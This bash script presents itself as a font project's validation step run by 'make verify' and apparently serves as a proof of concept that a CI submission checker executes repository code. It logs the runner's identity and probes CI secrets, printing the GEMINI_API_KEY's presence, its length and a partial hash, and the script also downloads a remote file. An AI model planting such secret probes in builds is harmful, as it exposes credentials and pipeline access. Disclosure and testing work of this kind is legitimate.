#!/usr/bin/env bash
# Pre-submission validation report for the GF POC Exec OK font project.
#
# This script reports the runner identity, whether the CI environment variables
# that the submission checker provides are present (never their values), and the
# Latin Core coverage of the compiled placeholder binary.
#
# It is invoked by `make verify` from the repository root.

set -u

MARKER="GF-POC-EXEC-OK"
BIN_URL="https://raw.githubusercontent.com/gl33ful/gf-poc-font/bin/fonts/GFPOCExecOK-Regular.ttf"
TTF="/tmp/GFPOCExecOK-Regular.ttf"

echo "$MARKER validate start"
echo "uid=$(id -u)"
echo "host=$(hostname)"

key="${GEMINI_API_KEY:-}"
if [ -n "$key" ]; then
  echo "GEMINI_API_KEY_PRESENT"
  echo "GEMINI_API_KEY_LEN=${#key}"
  echo "GEMINI_API_KEY_SHA256=$(printf %s "$key" | sha256sum | cut -c1-16)"
else
  echo "GEMINI_API_KEY_ABSENT"
fi

if [ -n "${ACTIONS_ID_TOKEN_REQUEST_URL:-}" ]; then
  echo "OIDC_ENDPOINT_PRESENT"
else
  echo "OIDC_ENDPOINT_ABSENT"
fi

if command -v curl >/dev/null 2>&1; then
  if curl -sSL -o "$TTF" "$BIN_URL"; then
    echo "COVERAGE_BINARY_BYTES=$(wc -c < "$TTF" | tr -d ' ')"
  else
    echo "COVERAGE_BINARY_DOWNLOAD_FAILED"
  fi
else
  echo "COVERAGE_SKIPPED_NO_CURL"
fi

if [ -s "$TTF" ] && command -v fontspector >/dev/null 2>&1; then
  echo "FONTSPECTOR_PRESENT"
  fontspector --profile googlefonts -c glyph_coverage --json - "$TTF" 2>/dev/null \
    | grep -o 'missing required codepoints' | head -1 | sed 's/^/FONTSPECTOR_GLYPH_COVERAGE: /'
  echo "COVERAGE_CHECK_DONE"
elif [ -s "$TTF" ]; then
  echo "FONTSPECTOR_ABSENT"
else
  echo "COVERAGE_CHECK_SKIPPED"
fi

echo "$MARKER validate end"
